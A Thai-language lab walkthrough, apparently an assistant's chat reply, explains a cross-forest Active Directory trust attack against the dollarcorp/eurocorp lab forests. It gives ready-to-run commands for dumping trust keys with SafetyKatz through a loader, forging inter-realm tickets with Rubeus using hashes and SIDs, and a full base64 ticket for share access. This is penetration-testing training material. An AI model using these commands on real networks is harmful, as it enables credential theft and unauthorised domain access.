# Cross Trust Attack กลุ่มที่ 2 — ข้าม Forest

---

## ก่อนอื่นต้องเข้าใจความต่างจากกลุ่มที่ 1

---

## กลุ่มที่ 1 vs กลุ่มที่ 2

```
กลุ่มที่ 1 (Child → Parent)
→ อยู่ใน Forest เดียวกัน
→ ใช้ sIDHistory ได้
→ ได้สิทธิ์ Enterprise Admin เลย!

กลุ่มที่ 2 (Cross Forest)
→ ต่าง Forest กัน
→ ใช้ sIDHistory ไม่ได้!
→ ได้แค่สิทธิ์ที่ Trust อนุญาตเท่านั้น
```

---

## ทำไม sIDHistory ใช้ไม่ได้ข้าม Forest?

เพราะ Windows มีระบบป้องกันชื่อ **SID Filtering** ครับ

```
ภายใน Forest เดียวกัน → เชื่อถือ sIDHistory
ข้าม Forest            → SID Filtering บล็อก sIDHistory ทันที!
```

เปรียบเหมือน

```
ภายในบริษัทเดียวกัน  → บัตรพนักงานเก่าใช้ได้
ข้ามไปบริษัทอื่น     → บัตรพนักงานเก่าใช้ไม่ได้เลย
                        ต้องแสดงบัตรที่บริษัทนั้นยอมรับเท่านั้น
```

---

## Forest ในแล็บนี้

```
moneycorp.local
    └── dollarcorp.moneycorp.local  ← เราอยู่ตรงนี้
    
eurocorp.local                      ← เป้าหมาย
    └── eu.eurocorp.local
            └── eu-sql
```

มี External Trust ระหว่าง dollarcorp และ eurocorp ครับ

---

## เป้าหมายของกลุ่มที่ 2

```
ไม่ใช่การได้ DA ของ eurocorp ครับ!

แต่คือ → เข้าถึง SharedwithDCorp Share 
          บน DC ของ eurocorp.local
```

---

## ขั้นตอนการโจมตี

**ขั้นที่ 1 — ดึง Trust Key ของ External Trust**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-trust /patch"
```

```powershell
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe -args "lsadump::evasive-trust /patch" "exit"
```

หรือ

```powershell
SafetyKatz.exe -Command '"lsadump::lsa /patch"'
```

→ ได้ **NTLM Hash ของ External Trust Key** มาครับ

---

**ขั้นที่ 2 — Forge Inter-realm TGT**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/EUROCORP.LOCAL /rc4:8dcfee918b47ef114e831d49b53b7704 /domain:eurocorp.local /sid:S-1-5-21-719815819-3726368948-3917688648 /sids:S-1-5-21-335606122-960912869-3279953914-519 /ldap /user:Administrator /nowrap
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/eurocorp.local /domain:eurocorp.local /rc4:8dcfee918b47ef114e831d49b53b7704 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/DOLLARCORP.MONEYCORP.LOCAL /rc4:163373571e6c3e09673010fd60accdf0 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/DOLLARCORP.MONEYCORP.LOCAL /aes256:964a5fd4834398c7760aa9c95cd7597e8494ce207abe16373d5be2e33338b92e /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```

ค่าสำคัญครับ

```
/rc4  → NTLM Hash ของ External Trust Key
/sid  → SID ของ dollarcorp
/sids → SID ของ eurocorp ที่ Trust อนุญาต
```

→ ได้ **Forged Ticket** เป็น Base64 มาครับ

---

**ขั้นที่ 3 — เอา Ticket ไปขอเข้าถึง eurocorp**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args asktgs /service:cifs/eurocorp-dc.eurocorp.LOCAL /dc:eurocorp-dc.eurocorp.LOCAL /ptt /ticket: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
```

→ เข้าถึง SharedwithDCorp Share บน eurocorp ได้ครับ!

---

## เปรียบเทียบกลุ่มที่ 1 และ 2

```
กลุ่มที่ 1               กลุ่มที่ 2
Trust Key ภายใน Forest   Trust Key ข้าม Forest
ใช้ sIDHistory ได้        SID Filtering บล็อก
ได้ Enterprise Admin      ได้แค่ที่ Trust อนุญาต
```

---

## สรุปง่ายๆ

```
กลุ่มที่ 1 → เหมือนย้ายแผนก แต่ยังอยู่บริษัทเดิม
             บัตรเก่าใช้ได้ → ได้สิทธิ์สูงสุด

กลุ่มที่ 2 → ข้ามไปบริษัทอื่น
             บัตรเก่าใช้ไม่ได้ → ได้แค่ห้องที่เขาอนุญาต
```

---

อยากไปดูกลุ่มที่ 3 MSSQL Database Links ต่อเลยไหมครับ?